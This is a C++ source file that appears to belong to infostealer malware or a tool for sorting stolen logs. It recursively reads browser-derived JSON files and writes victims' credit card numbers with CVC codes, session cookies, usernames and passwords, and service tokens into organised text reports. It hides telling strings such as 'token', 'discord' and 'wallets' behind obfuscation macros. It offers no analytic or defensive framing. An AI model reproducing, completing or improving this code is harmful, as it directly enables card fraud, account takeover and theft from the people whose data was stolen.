#include "browser_report.h"
#include "file_utils.h"

#include <algorithm>
#include <cctype>
#include <string>
#include <vector>

namespace {

void append_line(const std::wstring& path, const std::string& line) {
    const std::wstring parent = path.substr(0, path.find_last_of(L"\\/"));
    if (!parent.empty()) ensure_directory(parent);

    HANDLE file = CreateFileW(path.c_str(), FILE_APPEND_DATA, FILE_SHARE_READ,
                              nullptr, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL,
                              nullptr);
    if (file == INVALID_HANDLE_VALUE) return;
    const std::string data = line + "\r\n";
    DWORD written = 0;
    WriteFile(file, data.data(), static_cast<DWORD>(data.size()), &written,
              nullptr);
    CloseHandle(file);
}

std::string lower_ascii(std::string value) {
    std::transform(value.begin(), value.end(), value.begin(),
                   [](unsigned char ch) {
                       return static_cast<char>(std::tolower(ch));
                   });
    return value;
}

std::vector<std::string> parse_flat_objects(const std::string& json) {
    std::vector<std::string> objects;
    size_t start = std::string::npos;
    int depth = 0;
    bool in_string = false;
    bool escaped = false;

    for (size_t i = 0; i < json.size(); ++i) {
        const char ch = json[i];
        if (in_string) {
            if (escaped) {
                escaped = false;
            } else if (ch == '\\') {
                escaped = true;
            } else if (ch == '"') {
                in_string = false;
            }
            continue;
        }
        if (ch == '"') {
            in_string = true;
        } else if (ch == '{') {
            if (depth == 0) start = i;
            ++depth;
        } else if (ch == '}' && depth > 0) {
            --depth;
            if (depth == 0 && start != std::string::npos) {
                objects.push_back(json.substr(start, i - start + 1));
                start = std::string::npos;
            }
        }
    }
    return objects;
}

std::string json_string(const std::string& object, const std::string& key) {
    const std::string marker = "\"" + key + "\"";
    size_t position = object.find(marker);
    if (position == std::string::npos) return {};
    position = object.find(':', position + marker.size());
    if (position == std::string::npos) return {};
    ++position;
    while (position < object.size() &&
           std::isspace(static_cast<unsigned char>(object[position]))) {
        ++position;
    }
    if (position >= object.size()) return {};

    if (object[position] != '"') {
        const size_t end = object.find_first_of(",}\r\n", position);
        return object.substr(position, end - position);
    }

    ++position;
    std::string result;
    bool escaped = false;
    for (; position < object.size(); ++position) {
        const char ch = object[position];
        if (escaped) {
            if (ch == 'u' && position + 4 < object.size()) {
                result += '?';
                position += 4;
            } else {
                result.push_back(ch);
            }
            escaped = false;
        } else if (ch == '\\') {
            escaped = true;
        } else if (ch == '"') {
            break;
        } else {
            result.push_back(ch);
        }
    }
    return result;
}

std::string sanitize_field(std::string value) {
    for (char& ch : value) {
        if (ch == '\r' || ch == '\n' || ch == '\t') ch = ' ';
    }
    return value;
}

bool is_non_browser_root(const std::wstring& current,
                         const std::wstring& source_dir,
                         const std::wstring& name) {
    if (_wcsicmp(current.c_str(), source_dir.c_str()) != 0) return false;
    const std::string lower = lower_ascii(narrow_utf8(name));
    const char* excluded[] = {
        "apps", "browser", "credentials", XOBF("discord"), "files", "games",
        "screen", "software", "system", "telegram_tdata", XOBF("wallets")};
    for (const char* item : excluded) {
        if (lower == item) return true;
    }
    return false;
}

std::string get_profile_label(const std::wstring& source_dir,
                              const std::wstring& file_path) {
    std::wstring relative;
    if (file_path.size() > source_dir.size() &&
        _wcsnicmp(file_path.c_str(), source_dir.c_str(), source_dir.size()) == 0) {
        relative = file_path.substr(source_dir.size());
    } else {
        relative = file_path;
    }
    const size_t slash = relative.find_last_of(L"\\/");
    if (slash != std::wstring::npos) relative.resize(slash);
    while (!relative.empty() &&
           (relative.front() == L'\\' || relative.front() == L'/')) {
        relative.erase(relative.begin());
    }
    return narrow_utf8(relative);
}

void scan_directory(const std::wstring& source_dir,
                    const std::wstring& current,
                    const std::wstring& out_dir,
                    BrowserReportStats& stats) {
    WIN32_FIND_DATAW data = {};
    HANDLE find = FindFirstFileW(join_path(current, L"*").c_str(), &data);
    if (find == INVALID_HANDLE_VALUE) return;

    do {
        if (wcscmp(data.cFileName, L".") == 0 ||
            wcscmp(data.cFileName, L"..") == 0 ||
            (data.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT)) {
            continue;
        }

        const std::wstring path = join_path(current, data.cFileName);
        if (data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            if (is_non_browser_root(current, source_dir, data.cFileName)) {
                continue;
            }
            scan_directory(source_dir, path, out_dir, stats);
            continue;
        }

        const std::string name = lower_ascii(narrow_utf8(data.cFileName));
        if (name.find(".json") == std::string::npos) continue;

        std::vector<BYTE> bytes;
        if (!read_all_bytes(path, bytes)) continue;
        const std::string json(bytes.begin(), bytes.end());
        const std::string label = get_profile_label(source_dir, path);
        const auto objects = parse_flat_objects(json);

        if (name.find("card") != std::string::npos ||
            name.find("payment") != std::string::npos) {
            for (const auto& object : objects) {
                const std::string number = json_string(object, "number");
                if (number.empty()) continue;
                const std::string card_name = json_string(object, "name");
                const std::string month = json_string(object, "month");
                const std::string year = json_string(object, "year");
                const std::string cvc = json_string(object, "cvc");
                append_line(
                    join_path(out_dir, L"browser\\cards.txt"),
                    "[" + label + "] " + sanitize_field(card_name) + " | " +
                    sanitize_field(number) + " | " + month + "/" + year +
                    " | CVC=" + cvc);
                ++stats.cards;
            }
        } else if (name.find("cookie") != std::string::npos) {
            for (const auto& object : objects) {
                const std::string host = json_string(object, "host");
                const std::string cookie_name = json_string(object, "name");
                const std::string value = json_string(object, "value");
                if (host.empty() || cookie_name.empty()) continue;
                append_line(
                    join_path(out_dir, XOBFW(L"browser\\cookies.txt")),
                    "[" + label + "] " + host + "\t" +
                    json_string(object, "path") + "\t" +
                    json_string(object, "is_secure") + "\t" +
                    json_string(object, "is_httponly") + "\t" +
                    json_string(object, "expires") + "\t" +
                    cookie_name + "\t" + value);
                ++stats.cookies;
            }
        } else if (name.find("password") != std::string::npos ||
                   name.find("login") != std::string::npos) {
            for (const auto& object : objects) {
                const std::string password =
                    !json_string(object, "password").empty()
                        ? json_string(object, "password")
                        : json_string(object, "password_value");
                if (password.empty()) continue;
                const std::string username =
                    !json_string(object, "username").empty()
                        ? json_string(object, "username")
                        : json_string(object, "username_value");
                const std::string origin =
                    !json_string(object, "url").empty()
                        ? json_string(object, "url")
                        : json_string(object, "origin_url");
                append_line(
                    join_path(out_dir, L"browser\\passwords.txt"),
                    "[" + label + "] " + sanitize_field(origin) + " | " +
                    sanitize_field(username) + " | " + sanitize_field(password));
                ++stats.passwords;
            }
        } else if (name.find(XOBF("token")) != std::string::npos) {
            for (const auto& object : objects) {
                const std::string token = json_string(object, XOBF("token"));
                if (token.empty()) continue;
                append_line(
                    join_path(out_dir, XOBFW(L"browser\\tokens.txt")),
                    "[" + label + "] " + json_string(object, "service") +
                    " | " + sanitize_field(token));
                ++stats.tokens;
            }
        }
    } while (FindNextFileW(find, &data));
    FindClose(find);
}

}  // namespace

bool has_browser_report_inputs(const std::wstring& source_dir) {
    if (!directory_exists(source_dir)) return false;
    std::vector<std::wstring> pending = {source_dir};
    while (!pending.empty()) {
        const std::wstring current = pending.back();
        pending.pop_back();

        WIN32_FIND_DATAW data = {};
        HANDLE find = FindFirstFileW(join_path(current, L"*").c_str(), &data);
        if (find == INVALID_HANDLE_VALUE) continue;
        do {
            if (wcscmp(data.cFileName, L".") == 0 ||
                wcscmp(data.cFileName, L"..") == 0 ||
                (data.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT)) {
                continue;
            }
            const std::wstring path = join_path(current, data.cFileName);
            if (data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                if (is_non_browser_root(current, source_dir,
                                        data.cFileName)) {
                    continue;
                }
                pending.push_back(path);
                continue;
            }
            const std::string name = lower_ascii(narrow_utf8(data.cFileName));
            if (name.find(".json") != std::string::npos &&
                (name.find("card") != std::string::npos ||
                 name.find("payment") != std::string::npos ||
                 name.find("cookie") != std::string::npos ||
                 name.find("password") != std::string::npos ||
                 name.find("login") != std::string::npos ||
                 name.find(XOBF("token")) != std::string::npos)) {
                FindClose(find);
                return true;
            }
        } while (FindNextFileW(find, &data));
        FindClose(find);
    }
    return false;
}

BrowserReportStats extract_browser_reports(const std::wstring& source_dir,
                                           const std::wstring& out_dir) {
    BrowserReportStats stats;
    if (!directory_exists(source_dir)) return stats;

    const std::wstring report_dir = join_path(out_dir, L"browser");
    ensure_directory(report_dir);
    scan_directory(source_dir, source_dir, out_dir, stats);
    return stats;
}
